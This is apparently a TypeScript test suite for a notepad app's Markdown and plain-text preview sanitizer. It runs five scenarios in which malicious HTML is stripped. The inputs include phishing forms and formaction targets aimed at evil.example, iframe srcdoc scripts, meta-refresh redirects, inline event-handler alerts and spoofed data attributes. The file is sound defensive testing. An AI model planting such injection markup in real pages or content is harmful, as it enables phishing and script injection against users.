import assert from 'node:assert/strict'
import { JSDOM } from 'jsdom'

// DOMPurify reads window/document at module initialization time, so set up JSDOM
// globals before dynamically importing the Notepad preview modules.
const dom = new JSDOM('<!doctype html><html><body></body></html>')
const { window: jsdomWindow } = dom
Object.defineProperty(globalThis, 'window', { value: jsdomWindow, configurable: true, writable: true })
Object.defineProperty(globalThis, 'document', { value: jsdomWindow.document, configurable: true, writable: true })
Object.defineProperty(globalThis, 'Node', { value: jsdomWindow.Node, configurable: true, writable: true })
Object.defineProperty(globalThis, 'Element', { value: jsdomWindow.Element, configurable: true, writable: true })
Object.defineProperty(globalThis, 'HTMLElement', { value: jsdomWindow.HTMLElement, configurable: true, writable: true })

async function main() {
  const {
    NOTEPAD_PREVIEW_PURIFY_CONFIG,
    renderNotepadMarkdown,
    sanitizeNotepadPreviewHtml,
  } = await import('../src/lightweight-office/editors/text-editor/markdown')
  const { renderPlainTextTableDocument } = await import('../src/lightweight-office/editors/notepad-tables')

  function parseFragment(html: string): HTMLElement {
    const root = jsdomWindow.document.createElement('div')
    root.innerHTML = html
    return root
  }

  console.log('--- Running Notepad Sanitization Test Suite ---')

  // SCENARIO 1: Shared sanitizer strips forbidden tags (style, forms, embedded/meta tags)
  {
    const malicious = [
      '<p>Safe intro</p>',
      '<style>body { display: none !important; }</style>',
      '<form action="https://evil.example"><fieldset><legend>Login</legend>',
      '<input type="password" name="pw">',
      '<textarea>secret</textarea>',
      '<select><option>a</option></select>',
      '<button formaction="https://evil.example/steal">Submit</button>',
      '</fieldset></form>',
      '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
      '<object data="https://evil.example/a.swf"></object>',
      '<embed src="https://evil.example/a.swf">',
      '<base href="https://evil.example/">',
      '<link rel="stylesheet" href="https://evil.example/a.css">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    ].join('')

    const sanitized = sanitizeNotepadPreviewHtml(malicious)
    const root = parseFragment(sanitized)

    const forbiddenTags = [
      'style', 'form', 'input', 'button', 'textarea', 'select', 'option',
      'fieldset', 'legend', 'iframe', 'object', 'embed', 'base', 'link', 'meta',
    ]
    for (const tag of forbiddenTags) {
      assert.equal(root.querySelector(tag), null, `Forbidden <${tag}> tag must be removed`)
    }
    assert.ok(sanitized.includes('Safe intro'), 'Benign text preserved')
    assert.equal(NOTEPAD_PREVIEW_PURIFY_CONFIG.ALLOW_DATA_ATTR, false, 'ALLOW_DATA_ATTR must be false')
    console.log('✔ Scenario 1 Passed: Forbidden tags stripped by sanitizeNotepadPreviewHtml')
  }

  // SCENARIO 2: Shared sanitizer strips inline styles, srcdoc, formaction, event handlers, and data-* attributes
  {
    const malicious = [
      '<div style="position:fixed;inset:0;background:red" onclick="alert(1)" onmouseover="alert(2)" ',
      'data-notepad-markdown-region="99" data-notepad-table-index="42" data-notepad-text-region="7" ',
      'data-notepad-new-table="true" data-custom="x">',
      '<img src="https://example.com/a.png" onerror="alert(3)" onload="alert(4)" style="width:9999px">',
      '<a href="https://example.com" formaction="https://evil.example" srcdoc="<p>bad</p>">Link</a>',
      '</div>',
    ].join('')

    const sanitized = sanitizeNotepadPreviewHtml(malicious)
    const root = parseFragment(sanitized)

    assert.equal(root.querySelector('[style]'), null, 'Inline style attributes must be removed')
    assert.equal(root.querySelector('[onclick]'), null, 'onclick handler must be removed')
    assert.equal(root.querySelector('[onmouseover]'), null, 'onmouseover handler must be removed')
    assert.equal(root.querySelector('[onerror]'), null, 'onerror handler must be removed')
    assert.equal(root.querySelector('[onload]'), null, 'onload handler must be removed')
    assert.equal(root.querySelector('[formaction]'), null, 'formaction attribute must be removed')
    assert.equal(root.querySelector('[srcdoc]'), null, 'srcdoc attribute must be removed')
    assert.equal(root.querySelector('[data-notepad-markdown-region]'), null, 'Spoofed data-notepad-markdown-region must be removed')
    assert.equal(root.querySelector('[data-notepad-table-index]'), null, 'Spoofed data-notepad-table-index must be removed')
    assert.equal(root.querySelector('[data-notepad-text-region]'), null, 'Spoofed data-notepad-text-region must be removed')
    assert.equal(root.querySelector('[data-notepad-new-table]'), null, 'Spoofed data-notepad-new-table must be removed')
    assert.equal(root.querySelector('[data-custom]'), null, 'Arbitrary data-* attributes must be removed')
    assert.equal(root.querySelector('a')?.getAttribute('href'), 'https://example.com', 'Safe link href preserved')
    console.log('✔ Scenario 2 Passed: Forbidden attributes and data-* attributes stripped')
  }

  // SCENARIO 3: renderNotepadMarkdown strips attacks in body and raw HTML tables while keeping trusted wrappers
  {
    const maliciousMarkdown = [
      '# Heading',
      '',
      'Hello **world** with [link](https://example.com) and `code`.',
      '',
      '<style>body{display:none}</style>',
      '<form action="https://evil.example"><input name="pw"><button>Steal</button></form>',
      '<div style="color:red" data-notepad-markdown-region="99">Spoofed region</div>',
      '',
      '<table data-notepad-table-index="99" data-notepad-new-table="true" style="position:fixed">',
      '<tbody><tr><td style="background:red" onclick="alert(1)"><style>td{}</style><form><input></form>Cell A</td></tr></tbody>',
      '</table>',
      '',
      'After table paragraph.',
    ].join('\n')

    const rendered = renderNotepadMarkdown(maliciousMarkdown)
    const root = parseFragment(rendered)

    assert.equal(root.querySelector('style'), null, 'No <style> survives in Markdown preview')
    assert.equal(root.querySelector('form'), null, 'No <form> survives in Markdown preview')
    assert.equal(root.querySelector('input'), null, 'No <input> survives in Markdown preview')
    assert.equal(root.querySelector('button'), null, 'No <button> survives in Markdown preview')
    assert.equal(root.querySelector('[style]'), null, 'No inline style survives in Markdown preview')
    assert.equal(root.querySelector('[onclick]'), null, 'No inline event handler survives in Markdown preview')
    assert.equal(root.querySelector('[data-notepad-table-index]'), null, 'Spoofed data-notepad-table-index stripped from table')
    assert.equal(root.querySelector('[data-notepad-new-table]'), null, 'Spoofed data-notepad-new-table stripped from table')

    const regions = root.querySelectorAll('[data-notepad-markdown-region]')
    assert.equal(regions.length, 2, 'Exactly 2 trusted markdown regions exist (before and after table)')
    assert.equal(regions[0].getAttribute('data-notepad-markdown-region'), '0')
    assert.equal(regions[1].getAttribute('data-notepad-markdown-region'), '1')
    assert.equal(root.querySelector('[data-notepad-markdown-region="99"]'), null, 'Spoofed region index 99 removed')

    const table = root.querySelector('table')
    assert.ok(table, 'Table element preserved')
    assert.equal(table.getAttribute('class'), 'notepad-md-table', 'Trusted notepad-md-table class applied')
    assert.ok(table.textContent?.includes('Cell A'), 'Table cell text preserved')
    console.log('✔ Scenario 3 Passed: renderNotepadMarkdown neutralizes body and table attacks while keeping trusted wrappers')
  }

  // SCENARIO 4: renderNotepadMarkdown preserves normal Markdown formatting and pipe tables
  {
    const benignMarkdown = [
      '# Title',
      '',
      '- Item 1',
      '- Item 2',
      '',
      '[Docs](https://example.com/docs)',
      '',
      '```ts',
      'const x = 1',
      '```',
      '',
      '| Col A | Col B |',
      '| --- | --- |',
      '| Val 1 | Val 2 |',
    ].join('\n')

    const rendered = renderNotepadMarkdown(benignMarkdown)
    const root = parseFragment(rendered)

    assert.equal(root.querySelector('h1')?.textContent, 'Title', 'Heading preserved')
    assert.equal(root.querySelectorAll('ul > li').length, 2, 'List items preserved')
    assert.equal(root.querySelector('a')?.getAttribute('href'), 'https://example.com/docs', 'Link preserved')
    assert.ok(root.querySelector('pre > code')?.textContent?.includes('const x = 1'), 'Code block preserved')
    const table = root.querySelector('table.notepad-md-table')
    assert.ok(table, 'Pipe table rendered with notepad-md-table class')
    assert.equal(table.querySelectorAll('th').length, 2, 'Table headers preserved')
    assert.equal(table.querySelectorAll('td').length, 2, 'Table cells preserved')
    assert.equal(root.querySelectorAll('[data-notepad-markdown-region]').length, 2, 'Trusted markdown region wrappers preserved')
    console.log('✔ Scenario 4 Passed: Benign Markdown formatting and pipe tables preserved')
  }

  // SCENARIO 5: Plain-text preview pipeline sanitizes raw tables and preserves zero-table / multi-table structure
  {
    // Zero-table plain-text document
    const zeroTableRoot = parseFragment(sanitizeNotepadPreviewHtml(renderPlainTextTableDocument('Just plain text\nLine 2')))
    let textIdx = 0
    let tableIdx = 0
    for (const child of Array.from(zeroTableRoot.children)) {
      if (child.tagName === 'DIV') {
        child.setAttribute('data-notepad-text-region', String(textIdx))
        textIdx += 1
      } else if (child.tagName === 'TABLE') {
        child.setAttribute('data-notepad-table-index', String(tableIdx))
        tableIdx += 1
      }
    }
    assert.equal(zeroTableRoot.children.length, 1, 'Zero-table plain text renders a single child')
    assert.equal(zeroTableRoot.children[0].tagName, 'DIV', 'Single child is a div')
    assert.equal(zeroTableRoot.children[0].getAttribute('data-notepad-text-region'), '0', 'Single div has data-notepad-text-region="0"')
    assert.equal(zeroTableRoot.children[0].textContent, 'Just plain text\nLine 2', 'Plain text content intact')

    // Multi-table plain-text document with malicious payloads inside raw HTML tables
    const plainWithMaliciousTables = [
      'Before table',
      '<table class="notepad-md-table" data-notepad-table-index="99" style="position:fixed"><tbody><tr><td><style>body{}</style><form><input><button>Go</button></form><div data-notepad-text-region="88">T1</div></td></tr></tbody></table>',
      'Between tables',
      '<table class="notepad-md-table" data-notepad-new-table="true"><tbody><tr><td onclick="alert(1)">T2</td></tr></tbody></table>',
      'After tables',
    ].join('\n')

    const plainRoot = parseFragment(sanitizeNotepadPreviewHtml(renderPlainTextTableDocument(plainWithMaliciousTables)))
    textIdx = 0
    tableIdx = 0
    for (const child of Array.from(plainRoot.children)) {
      if (child.tagName === 'DIV') {
        child.setAttribute('data-notepad-text-region', String(textIdx))
        textIdx += 1
      } else if (child.tagName === 'TABLE') {
        child.setAttribute('data-notepad-table-index', String(tableIdx))
        tableIdx += 1
      }
    }

    assert.equal(plainRoot.querySelector('style'), null, 'No <style> in plain-text table preview')
    assert.equal(plainRoot.querySelector('form'), null, 'No <form> in plain-text table preview')
    assert.equal(plainRoot.querySelector('input'), null, 'No <input> in plain-text table preview')
    assert.equal(plainRoot.querySelector('button'), null, 'No <button> in plain-text table preview')
    assert.equal(plainRoot.querySelector('[style]'), null, 'No inline style in plain-text table preview')
    assert.equal(plainRoot.querySelector('[onclick]'), null, 'No onclick in plain-text table preview')
    assert.equal(plainRoot.querySelector('[data-notepad-new-table]'), null, 'Spoofed data-notepad-new-table removed')
    assert.equal(plainRoot.querySelector('[data-notepad-text-region="88"]'), null, 'Nested spoofed data-notepad-text-region removed')

    const textRegions = plainRoot.querySelectorAll('[data-notepad-text-region]')
    assert.equal(textRegions.length, 3, 'Exactly 3 trusted plain-text regions')
    assert.deepEqual(
      Array.from(textRegions, (el) => el.getAttribute('data-notepad-text-region')),
      ['0', '1', '2'],
    )

    const tables = plainRoot.querySelectorAll('[data-notepad-table-index]')
    assert.equal(tables.length, 2, 'Exactly 2 trusted top-level tables')
    assert.deepEqual(
      Array.from(tables, (el) => el.getAttribute('data-notepad-table-index')),
      ['0', '1'],
    )
    assert.equal(tables[0].getAttribute('class'), 'notepad-md-table', 'Table class preserved')
    console.log('✔ Scenario 5 Passed: Plain-text preview sanitizes tables and re-tags trusted direct children')
  }

  console.log('\n========================================')
  console.log('ALL 5 NOTEPAD SANITIZATION SCENARIOS PASSED!')
  console.log('========================================\n')
}

main().catch((err) => {
  console.error(err)
  process.exit(1)
})
